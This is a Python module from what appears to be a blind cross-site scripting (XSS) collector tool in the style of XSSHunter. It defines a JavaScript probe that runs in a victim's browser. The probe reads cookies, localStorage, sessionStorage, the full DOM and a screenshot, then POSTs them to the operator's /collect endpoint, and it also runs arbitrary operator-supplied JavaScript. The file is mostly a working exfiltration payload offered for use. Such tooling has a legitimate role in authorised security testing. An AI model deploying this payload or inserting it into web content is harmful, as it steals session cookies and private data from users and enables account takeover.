"""Collector-side assets: the probe.js served to the victim browser.

interact.sh tells us a payload fired and which field. The probe collects the
heavy XSSHunter-style evidence (screenshot + DOM + cookies) and POSTs it to
our /collect endpoint, which is why the collector must be reachable from the
victim (a public host in a real engagement, not 127.0.0.1).
"""

# %(base)s = public collector base URL, %(token)s = per-field token.
# html2canvas is fetched from the collector itself (/html2canvas.js) so the
# probe has no third-party dependency and works even with strict CSP allowing
# only our host.
PROBE_JS = r"""(function(){
  var BASE=%(base)r, TOKEN=%(token)r;
  function post(shot){
    try{
      var data={
        token:TOKEN,
        url:location.href,
        referer:document.referrer,
        cookies:document.cookie,
        local_storage:JSON.stringify(window.localStorage),
        session_storage:JSON.stringify(window.sessionStorage),
        dom:document.documentElement.outerHTML,
        screenshot:shot||'',
        user_agent:navigator.userAgent
      };
      var xhr=new XMLHttpRequest();
      xhr.open('POST',BASE+'/collect',true);
      xhr.setRequestHeader('Content-Type','application/json');
      xhr.send(JSON.stringify(data));
    }catch(e){}
  }
  // Try screenshot via html2canvas served from our collector; fall back to
  // DOM-only capture if it can't load (still very useful).
  var s=document.createElement('script');
  s.src=BASE+'/html2canvas.js';
  s.onload=function(){
    try{
      html2canvas(document.body,{logging:false,useCORS:true}).then(function(c){
        post(c.toDataURL('image/png'));
      }).catch(function(){post('');});
    }catch(e){post('');}
  };
  s.onerror=function(){post('');};
  document.body.appendChild(s);
  // --- user custom JS (ezXSS-style) runs in the victim context ---
  try{%(custom)s}catch(e){}
})();"""


def probe_js(base_url, token, custom_js=""):
    return PROBE_JS % {"base": base_url.rstrip("/"), "token": token,
                       "custom": custom_js or ""}
